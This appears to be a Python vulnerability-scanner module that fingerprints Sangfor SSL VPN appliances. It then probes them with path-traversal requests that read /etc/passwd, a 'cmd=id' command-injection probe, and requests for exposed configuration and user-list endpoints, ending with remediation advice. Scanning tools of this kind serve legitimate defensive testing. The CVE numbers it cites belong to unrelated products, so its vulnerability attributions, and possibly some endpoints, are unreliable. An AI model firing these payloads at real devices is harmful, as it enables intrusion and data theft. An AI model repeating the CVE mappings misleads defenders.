"""深信服 SSL VPN 检测 POC

深信服 SSL VPN 是国内政府/国企/教育机构使用最广泛的远程接入设备。
覆盖多个高危漏洞：
  - 任意文件读取 (CVE-2022-30525 / php 接口路径穿越)
  - 命令注入 (CVE-2023-21811 等)
  - 未授权信息泄露 (用户列表 / 配置文件)
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class SangforVPNPOC(BasePOC):
    tags = ["sangfor", "vpn", "ssl", "china", "rce", "info_leak"]
    name = "深信服 SSL VPN 任意文件读取/RCE"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    FINGERPRINT_PATHS = [
        "/", "/por/", "/por/login.csp",
        "/por/index.csp", "/por/login.html",
        "/por/portal/", "/favicon.ico",
    ]

    VULN_PATHS = [
        # CVE-2022-30525 etc. 任意文件读取（路径穿越）
        ("/por/opr/viewLog.csp?logFile=../../../../etc/passwd",
         ["root:", "daemon:"], "viewLog.csp 任意文件读取"),
        ("/por/download.csp?file=../../../../etc/passwd",
         ["root:"], "download.csp 任意文件读取"),
        ("/por/opr/file_read.csp?path=../../../../etc/passwd",
         ["root:", "daemon:"], "file_read.csp 任意文件读取"),
        # 命令注入探测（CVE-2023-21811 等）
        ("/por/login.csp?cmd=id",
         ["uid=", "gid="], "login.csp 命令注入探测"),
        ("/por/tool/debug.csp",
         ["debug", "cmd", "exec"], "debug.csp 调试接口"),
        # 敏感信息
        ("/por/sys/conf/sangfor.conf", ["conf", "sangfor", "config"], "系统配置暴露"),
        ("/por/auth/user_list.csp", ["user", "list", "auth"], "用户列表接口"),
        # API 接口
        ("/por/api/status.csp", ["status", "server", "running"], "服务器状态接口"),
        ("/por/version.csp", ["version", "build", "sangfor"], "版本信息"),
        # 客户端下载
        ("/por/download/EasyConnectInstaller.exe", ["exe"], "EasyConnect 客户端下载"),
    ]

    SF_INDICATORS = [
        "sangfor", "Sangfor", "深信服",
        "SANGFOR", "Sangfor SSL VPN",
        "EasyConnect", "Easyconnect",
        "Sangfor Technologies",
        "/por/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_sangfor = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue

            combined = text + str(headers)
            if any(ind.lower() in combined.lower() for ind in self.SF_INDICATORS):
                is_sangfor = True
                break

            # Server/Cookie 特征
            server = headers.get("Server", "")
            if "sangfor" in server.lower() or "SANGFOR" in server:
                is_sangfor = True
                break

            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["SANGFOR", "SF_", "SSLVPN", "EASYCONNECT"]):
                    is_sangfor = True
                    break

            # CSpire / CSP 特征
            if ".csp" in text or "csp" in str(headers).lower():
                if "login" in text.lower() or "vpn" in text.lower():
                    is_sangfor = True
                    break

            if is_sangfor:
                break

        if not is_sangfor:
            return None

        self.logger.log("  [SangforVPN] 检测到深信服 SSL VPN，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            file_read_found = any("任意文件读取" in f["desc"] for f in findings)
            cmd_found = any("命令注入" in f["desc"] for f in findings)

            detail_lines = [f"深信服 SSL VPN 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            if file_read_found:
                detail_lines.append(
                    "\n任意文件读取可导致：\n"
                    "  - 读取 /etc/passwd 获取系统用户\n"
                    "  - 读取 sangfor.conf 获取设备配置和密钥\n"
                    "  - 读取 VPN 日志获取用户连接记录\n"
                    "  - 配合其他漏洞实现权限提升"
                )
            if cmd_found:
                detail_lines.append(
                    "\n命令注入漏洞！可通过构造恶意参数执行系统命令，\n"
                    "直接获取设备 shell 权限。"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 升级深信服 SSL VPN 到最新版本（M7.6.7R1+/M8.0+）\n"
                    "2. 联系深信服 400 获取安全补丁\n"
                    "3. 限制 /por/ 管理接口仅内网运维 IP 访问\n"
                    "4. 配置防火墙限制 VPN 设备管理端口的外部访问\n"
                    "5. 定期审计设备日志，排查异常文件访问请求\n"
                    "6. 更换默认的管理员账户密码"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为深信服 SSL VPN，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="深信服 SSL VPN 指纹已确认",
            solution="确认设备型号和版本后查找对应 CVE，联系深信服获取安全补丁",
        ))
        return True
